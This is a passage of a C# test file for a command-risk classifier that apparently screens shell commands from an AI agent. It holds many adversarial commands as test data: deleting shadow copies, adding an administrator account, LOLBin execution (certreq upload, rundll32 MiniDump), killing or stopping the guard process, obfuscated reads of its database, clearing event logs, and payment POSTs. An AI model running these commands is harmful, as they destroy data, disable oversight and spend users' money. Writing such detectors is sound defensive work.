        { "replace_file", CommandShell.Cmd, JoinCmd("replace", "new.txt", "existing_dir", "/r"), RiskCategory.Delete },
        { "robocopy_move", CommandShell.Cmd, JoinCmd("robocopy", "src", "dst", "/e", "/move"), RiskCategory.Delete },
        { "robocopy_mov", CommandShell.Cmd, JoinCmd("robocopy", "src", "dst", "/mov"), RiskCategory.Delete },
        { "cipher_e", CommandShell.Cmd, JoinCmd(Word("ci", "pher"), "/e", "/s:docs"), RiskCategory.System },
        { "net_user_add", CommandShell.Cmd, JoinCmd("net", "user", "testacct", "Pass123!", "/add"), RiskCategory.System },
        { "net_localgroup_add", CommandShell.Cmd, JoinCmd("net", "localgroup", "administrators", "testacct", "/add"), RiskCategory.System },
        { "certreq_post", CommandShell.PowerShell, JoinCmd(Word("cert", "req"), "-Post", "-config", "https://example.com/upload", @"D:\Xiansi\playground\a.txt"), RiskCategory.RemoteExec },
        { "bitsadmin_notify", CommandShell.PowerShell, JoinCmd(Word("bits", "admin"), Word("/setnotify", "cmdline"), "job1", "cmd.exe", "\"/c del D:\\Xiansi\\playground\\a.txt\""), RiskCategory.RemoteExec },
        { "odbcconf", CommandShell.PowerShell, JoinCmd(Word("odbc", "conf"), "/s", "/a", @"{REGSVR D:\Xiansi\playground\sample.dll}"), RiskCategory.RemoteExec },
        { "pcalua", CommandShell.PowerShell, JoinCmd(Word("pca", "lua"), "-a", "cmd.exe", "-c", "\"/c del D:\\Xiansi\\playground\\a.txt\""), RiskCategory.Obfuscated },
        { "rundll32_dump_self", CommandShell.PowerShell, JoinCmd(Word("rundll", "32.exe"), Word("com", "svcs.dll,") + Word("Mini", "Dump"), "4242", @"D:\Xiansi\playground\out.bin", "full"), RiskCategory.MoneyOrSelf },
        { "rundll32_launchapp", CommandShell.PowerShell, JoinCmd(Word("rundll", "32.exe"), Word("pcw", "utl.dll,") + Word("Launch", "Application"), "notepad.exe"), RiskCategory.Obfuscated },
        { "cim_stopservice", CommandShell.PowerShell, JoinCmd("Get-CimInstance", "Win32_Service", "-Filter", "\"Name='XiansiGuard'\"", "|", "Invoke-CimMethod", "-MethodName", "StopService"), RiskCategory.MoneyOrSelf },
        { "wmi_process_create", CommandShell.PowerShell, JoinCmd("Invoke-WmiMethod", "-Class", "Win32_Process", "-Name", "Create", "-ArgumentList", "'cmd /c del a.txt'"), RiskCategory.Obfuscated },
        { "cim_stdregprov", CommandShell.PowerShell, JoinCmd("Invoke-CimMethod", "-Namespace", "root/default", "-ClassName", "StdRegProv", "-MethodName", "SetStringValue"), RiskCategory.System },
        { "remove_cim_service", CommandShell.PowerShell, JoinCmd("Remove-CimInstance", "-Query", "\"SELECT * FROM Win32_Service WHERE Name='XiansiGuard'\""), RiskCategory.MoneyOrSelf },
        { "wmic_process_create", CommandShell.Cmd, JoinCmd("wmic", "process", "call", "create", "\"cmd /c del target.txt\""), RiskCategory.Obfuscated },
        { "wmic_shadow_del", CommandShell.Cmd, JoinCmd("wmic", Word("shadow", "copy"), "delete", "/nointeractive"), RiskCategory.Delete },
        { "git_checkout_dot", CommandShell.Bash, "git checkout -- .", RiskCategory.Delete },
        { "git_restore_dot", CommandShell.Bash, "git restore .", RiskCategory.Delete },
        { "git_push_force", CommandShell.Bash, "git push --force origin main", RiskCategory.Delete },
        { "git_branch_D", CommandShell.Bash, "git branch -D feature", RiskCategory.Delete },
        { "git_filter_branch", CommandShell.Bash, "git filter-branch --tree-filter 'rm -f secret.txt' HEAD", RiskCategory.Delete },
        { "git_c_fsmonitor_obf", CommandShell.Bash, "git -c core.fsmonitor='rm -rf build' status", RiskCategory.Obfuscated },
        { "git_c_fsmonitor_del", CommandShell.Bash, "git -c core.fsmonitor='rm -rf build' status", RiskCategory.Delete },
        { "tar_remove_files", CommandShell.Bash, "tar --remove-files -cf out.tar build", RiskCategory.Delete },
        { "rsync_delete", CommandShell.Bash, "rsync -av --delete src/ dst/", RiskCategory.Delete },
    };

    public static TheoryData<string, CommandShell, string, RiskCategory> Module9_SelfProtectionAndPaymentCases() => new()
    {
        { "drive_relative_self", CommandShell.Cmd, @"type D:..\..\data\guard.db", RiskCategory.MoneyOrSelf },
        { "cmd_cd_then_read_self", CommandShell.Cmd, @"cd ..\.. & type data\guard.db", RiskCategory.MoneyOrSelf },
        { "bash_cd_then_read_self", CommandShell.Bash, "cd ../.. && cat data/guard.db", RiskCategory.MoneyOrSelf },
        { "ps_set_location_self", CommandShell.PowerShell, @"Set-Location D:\Xiansi; Get-Content data\guard\guard.json", RiskCategory.MoneyOrSelf },
        { "ps_push_location_self", CommandShell.PowerShell, @"Push-Location D:\Xiansi; Get-ChildItem .\app", RiskCategory.MoneyOrSelf },
        { "ps_new_psdrive_self", CommandShell.PowerShell, @"New-PSDrive -Name X -PSProvider FileSystem -Root D:\Xiansi; Get-Content X:\data\guard\guard.json", RiskCategory.MoneyOrSelf },
        { "tar_c_self_dir", CommandShell.Bash, "tar -cf out.tar -C /d/Xiansi data", RiskCategory.MoneyOrSelf },
        { "cmd_set_var_self", CommandShell.Cmd, @"set p=D:\Xiansi\data & type %p%\guard.db", RiskCategory.MoneyOrSelf },
        { "bash_var_self", CommandShell.Bash, "p=/d/Xiansi/data; cat \"$p/guard.db\"", RiskCategory.MoneyOrSelf },
        { "ps_var_interp_self", CommandShell.PowerShell, @"$root = 'D:\Xiansi'; Get-Content ""$root\data\guard\guard.json""", RiskCategory.MoneyOrSelf },
        { "ps_format_f_self", CommandShell.PowerShell, @"$p = '{0}\{1}\guard.json' -f 'D:\Xiansi','data'; Get-Content $p", RiskCategory.MoneyOrSelf },
        { "ps_creplace_self", CommandShell.PowerShell, @"$p = 'D:\Xiansi\xata\guard.json' -creplace 'x','d'; Get-Content $p", RiskCategory.MoneyOrSelf },
        { "ps_plus_concat_self", CommandShell.PowerShell, @"$a = 'D:\Xiansi\'; $b = 'data\guard.json'; Get-Content ($a + $b)", RiskCategory.MoneyOrSelf },
        { "ps_join_path_self", CommandShell.PowerShell, @"Join-Path 'D:\Xiansi' 'data\guard\guard.json' | Get-Content", RiskCategory.MoneyOrSelf },
        { "ps_readalltext_concat_self", CommandShell.PowerShell, @"[IO.File]::ReadAllText(('D:\Xiansi\' + 'data\guard\guard.json'))", RiskCategory.MoneyOrSelf },
        { "taskkill_colon_pid", CommandShell.PowerShell, "taskkill /f /pid:4242", RiskCategory.MoneyOrSelf },
        { "taskkill_colon_im", CommandShell.PowerShell, "taskkill /f /im:Xiansi.Guard.exe", RiskCategory.MoneyOrSelf },
        { "taskkill_fi_im", CommandShell.Cmd, "taskkill /f /fi \"IMAGENAME eq Xiansi.Guard.exe\"", RiskCategory.MoneyOrSelf },
        { "taskkill_fi_pid", CommandShell.Cmd, "taskkill /f /fi \"PID eq 4242\"", RiskCategory.MoneyOrSelf },
        { "tskill_self_pid", CommandShell.Cmd, "tskill 4242", RiskCategory.MoneyOrSelf },
        { "ntsd_self_pid", CommandShell.Cmd, "ntsd -c q -p 4242", RiskCategory.MoneyOrSelf },
        { "bash_kill_neg_pid", CommandShell.Bash, "kill -9 -4242", RiskCategory.MoneyOrSelf },
        { "bash_pkill_substring", CommandShell.Bash, "pkill Xiansi", RiskCategory.MoneyOrSelf },
        { "ps_where_id_self", CommandShell.PowerShell, "Get-Process | Where-Object Id -eq 4242 | Stop-Process", RiskCategory.MoneyOrSelf },
        { "ps_stop_inputobject", CommandShell.PowerShell, "Stop-Process -InputObject (Get-Process -Id 4242)", RiskCategory.MoneyOrSelf },
        { "wmic_multi_where_self", CommandShell.Cmd, "wmic process where \"Name='notepad.exe' or Name like 'Xiansi%'\" call terminate", RiskCategory.MoneyOrSelf },
        { "pipe_localhost", CommandShell.Cmd, @"echo hi > \\localhost\pipe\xiansi-guard", RiskCategory.MoneyOrSelf },
        { "pipe_127_0_0_1", CommandShell.Bash, "echo hi > //127.0.0.1/pipe/xiansi-guard", RiskCategory.MoneyOrSelf },
        { "net_pause_self", CommandShell.Cmd, "net pause XiansiGuard", RiskCategory.MoneyOrSelf },
        { "wmic_service_self", CommandShell.Cmd, "wmic service where \"name='XiansiGuard'\" call stopservice", RiskCategory.MoneyOrSelf },
        { "wevtutil_leading_r", CommandShell.Cmd, "wevtutil /r:localhost cl Application", RiskCategory.MoneyOrSelf },
        { "curl_xpost_glued", CommandShell.Bash, "curl -XPOST https://shop.example.com/api/checkout", RiskCategory.MoneyOrSelf },
        { "curl_d_glued", CommandShell.Bash, "curl -d\"amount=99\" https://shop.example.com/api/payment", RiskCategory.MoneyOrSelf },
        { "curl_request_eq_post", CommandShell.Bash, "curl --request=POST https://shop.example.com/api/transfer", RiskCategory.MoneyOrSelf },
        { "curl_json_pay", CommandShell.Bash, "curl --json '{\"amount\":50}' https://shop.example.com/api/pay", RiskCategory.MoneyOrSelf },
        { "wget_post_data_pay", CommandShell.Bash, "wget --post-data='amount=50' https://shop.example.com/api/donate", RiskCategory.MoneyOrSelf },
        { "pay_bili_live_gift", CommandShell.Bash, "curl -X POST https://api.live.bilibili.com/xlive/revenue/v1/gift/send -d 'num=1'", RiskCategory.MoneyOrSelf },
        { "pay_afdian", CommandShell.Bash, "curl -X POST https://afdian.com/api/order/create -d 'plan_id=1'", RiskCategory.MoneyOrSelf },
        { "pay_patreon", CommandShell.Bash, "curl -X POST https://api.patreon.com/oauth2/v2/pledges -d 'cents=500'", RiskCategory.MoneyOrSelf },
    };

    [Theory]
    [MemberData(nameof(Module1_EncodingAndDispatchCases))]
    [MemberData(nameof(Module2And3_WhatIfSelectStringAndParamPrefixCases))]
    [MemberData(nameof(Module4_DotNetComForEachAliasAndNestedPsCases))]
    [MemberData(nameof(Module5And6_CmdAndBashCases))]
    [MemberData(nameof(Module7And8_InterpretersSystemAndWmiCases))]
    [MemberData(nameof(Module9_SelfProtectionAndPaymentCases))]
    public void Rework_adversarial_case_hits_expected_category(string label, CommandShell shell, string command, RiskCategory expected)
    {
        var ct = TestContext.Current.CancellationToken;
        var cls = CreateReworkClassifier();
        var res = cls.Classify(new CommandRequest(shell, command, StandardTestOptions.CorpusWorkingDirectory), ct);

        Assert.True(res.Hit, $"Case '{label}' missed! cmd={command}");
        Assert.Contains(expected, res.Categories);
    }

    [Fact]
    public void DeletePlan_and_OverwritePlan_boundaries_and_benign_abbreviations()
    {
        var ct = TestContext.Current.CancellationToken;
        var cls = CreateReworkClassifier();
        var wd = StandardTestOptions.CorpusWorkingDirectory;

        // 1. -Rec 缩写 -> DeletePlan.Recursive = true
        var rec = cls.Classify(new CommandRequest(CommandShell.PowerShell, @"Remove-Item D:\Xiansi\playground\dir -Rec", wd), ct);
        Assert.NotNull(rec.Delete);
        Assert.True(rec.Delete.Targets[0].Recursive);

        // 2. -Recurse:0 -> DeletePlan.Recursive = false
        var rec0 = cls.Classify(new CommandRequest(CommandShell.PowerShell, @"Remove-Item D:\Xiansi\playground\dir -Recurse:0", wd), ct);
        Assert.NotNull(rec0.Delete);
        Assert.False(rec0.Delete.Targets[0].Recursive);

        // 3. -Inc / -Ex / -Fi 缩写 -> DeletePlan = null
        Assert.Null(cls.Classify(new CommandRequest(CommandShell.PowerShell, @"Remove-Item D:\Xiansi\playground\dir -Inc *.tmp", wd), ct).Delete);
        Assert.Null(cls.Classify(new CommandRequest(CommandShell.PowerShell, @"Remove-Item D:\Xiansi\playground\dir -Ex keep.txt", wd), ct).Delete);
        Assert.Null(cls.Classify(new CommandRequest(CommandShell.PowerShell, @"Remove-Item D:\Xiansi\playground\dir -Fi *.log", wd), ct).Delete);

        // 4. -Lit / -PSPath 对应 -LiteralPath -> 通配符按字面量保留 DeletePlan
        var lit = cls.Classify(new CommandRequest(CommandShell.PowerShell, @"Remove-Item -Lit D:\Xiansi\playground\a[1].txt", wd), ct);
        Assert.NotNull(lit.Delete);
        Assert.Equal(@"D:\Xiansi\playground\a[1].txt", lit.Delete.Targets[0].Path);

        var psPath = cls.Classify(new CommandRequest(CommandShell.PowerShell, @"Remove-Item -PSPath D:\Xiansi\playground\a[1].txt", wd), ct);
        Assert.NotNull(psPath.Delete);
        Assert.Equal(@"D:\Xiansi\playground\a[1].txt", psPath.Delete.Targets[0].Path);

        // 5. 控制流 if 块内删除与覆盖 -> 禁止产出 DeletePlan / OverwritePlan
        var ifDel = cls.Classify(new CommandRequest(CommandShell.PowerShell, @"if ($false) { Remove-Item D:\Xiansi\playground\a.txt }", wd), ct);
        Assert.True(ifDel.Hit);
        Assert.Null(ifDel.Delete);

        var ifOv = cls.Classify(new CommandRequest(CommandShell.PowerShell, @"if ($false) { Set-Content D:\Xiansi\playground\a.txt 'hi' }", wd), ct);
        Assert.True(ifOv.Hit);
        Assert.Null(ifOv.Overwrite);

        // 6. Set-Content 位置参数写入内容不得收入 OverwritePlan.Paths
        var scPos = cls.Classify(new CommandRequest(CommandShell.PowerShell, @"Set-Content D:\Xiansi\playground\a.txt 'hello world'", wd), ct);
        Assert.NotNull(scPos.Overwrite);
        Assert.Equal([@"D:\Xiansi\playground\a.txt"], scPos.Overwrite.Paths);

        // 7. 混合非覆盖语句 -> OverwritePlan = null
        var mixedOv = cls.Classify(new CommandRequest(CommandShell.PowerShell, @"Set-Content -Path D:\Xiansi\playground\a.txt -Value 'hi'; Start-Process notepad.exe", wd), ct);
        Assert.True(mixedOv.Hit);
        Assert.Null(mixedOv.Overwrite);

        // 8. -App / -NoC 缩写 -> 无害不误报
        Assert.False(cls.Classify(new CommandRequest(CommandShell.PowerShell, @"Out-File D:\Xiansi\playground\a.txt -App", wd), ct).Hit);
        Assert.False(cls.Classify(new CommandRequest(CommandShell.PowerShell, @"Out-File D:\Xiansi\playground\a.txt -NoC", wd), ct).Hit);

        // 9. copy /y new.txt existing_dir\ 与 cp -f new.txt existing_dir/ 拼源叶名，不收入目录路径
        var copyDir = cls.Classify(new CommandRequest(CommandShell.Cmd, @"copy /y new.txt existing_dir\", wd), ct);
        Assert.NotNull(copyDir.Overwrite);
        Assert.Equal([@"D:\Xiansi\playground\repo\existing_dir\new.txt"], copyDir.Overwrite.Paths);

        var cpDir = cls.Classify(new CommandRequest(CommandShell.Bash, "cp -f new.txt existing_dir/", wd), ct);
        Assert.NotNull(cpDir.Overwrite);
        Assert.Equal([@"D:\Xiansi\playground\repo\existing_dir\new.txt"], cpDir.Overwrite.Paths);

        // 10. xcopy 目标为目录 -> OverwritePlan = null
        var xcopyDir = cls.Classify(new CommandRequest(CommandShell.Cmd, @"xcopy src\a.txt dst\ /y", wd), ct);
        Assert.True(xcopyDir.Hit);
        Assert.Null(xcopyDir.Overwrite);

        // 11. Bash >| noclobber 正确产出 OverwritePlan；<> 使 OverwritePlan 失效
        var noclobber = cls.Classify(new CommandRequest(CommandShell.Bash, "echo hi >| existing.txt", wd), ct);
        Assert.NotNull(noclobber.Overwrite);
        Assert.Equal([@"D:\Xiansi\playground\repo\existing.txt"], noclobber.Overwrite.Paths);

        var rwRedir = cls.Classify(new CommandRequest(CommandShell.Bash, "cat <> existing.txt", wd), ct);
        Assert.True(rwRedir.Hit);
        Assert.Null(rwRedir.Overwrite);

        // 12. sed -i -e'...' existing.txt 正常产出 OverwritePlan
        var sedGlued = cls.Classify(new CommandRequest(CommandShell.Bash, "sed -i -e's/a/b/' existing.txt", wd), ct);
        Assert.NotNull(sedGlued.Overwrite);
        Assert.Equal([@"D:\Xiansi\playground\repo\existing.txt"], sedGlued.Overwrite.Paths);
    }

    public static TheoryData<string, CommandShell, string> ReworkBenignCases() => new()
    {
        { "utf16le_benign_ps1", CommandShell.PowerShell, @"& D:\Xiansi\playground\utf16le_bom_benign.ps1" },
        { "bash_command_v_query", CommandShell.Bash, "command -v rm" },
        { "py_readonly_open", CommandShell.Bash, "python3 py_readonly.py" },
        { "sys_vss_list", CommandShell.Cmd, JoinCmd(Word("vss", "admin"), "list", Word("sha", "dows")) },
        { "sys_bcd_enum", CommandShell.Cmd, JoinCmd(Word("bcd", "edit"), "/enum") },
        { "sys_icacls_readonly", CommandShell.Cmd, JoinCmd(Word("ic", "acls"), "existing.txt") },
        { "net_user_query", CommandShell.Cmd, "net user alice" },
        { "git_restore_staged", CommandShell.Bash, "git restore --staged README.md" },
        { "git_checkout_branch", CommandShell.Bash, "git checkout main" },
        { "awk_readonly_gt", CommandShell.Bash, "awk 'NR>1 {print $2}' existing.txt" },
        { "ps_whatif_true_literal", CommandShell.PowerShell, @"Remove-Item D:\Xiansi\playground\a.txt -WhatIf:$true" },
        { "ps_whatif_wi_alias", CommandShell.PowerShell, @"Remove-Item D:\Xiansi\playground\a.txt -Wi" },
    };

    [Theory]
    [MemberData(nameof(ReworkBenignCases))]
    public void Rework_benign_counterexamples_do_not_hit(string label, CommandShell shell, string command)
    {
        var ct = TestContext.Current.CancellationToken;
        var cls = CreateReworkClassifier();
        var res = cls.Classify(new CommandRequest(shell, command, StandardTestOptions.CorpusWorkingDirectory), ct);
        Assert.False(res.Hit, $"Benign case '{label}' falsely hit: {string.Join("; ", res.Findings.Select(f => $"{f.Category}:{f.RuleId}({f.Evidence})"))}");
    }
}
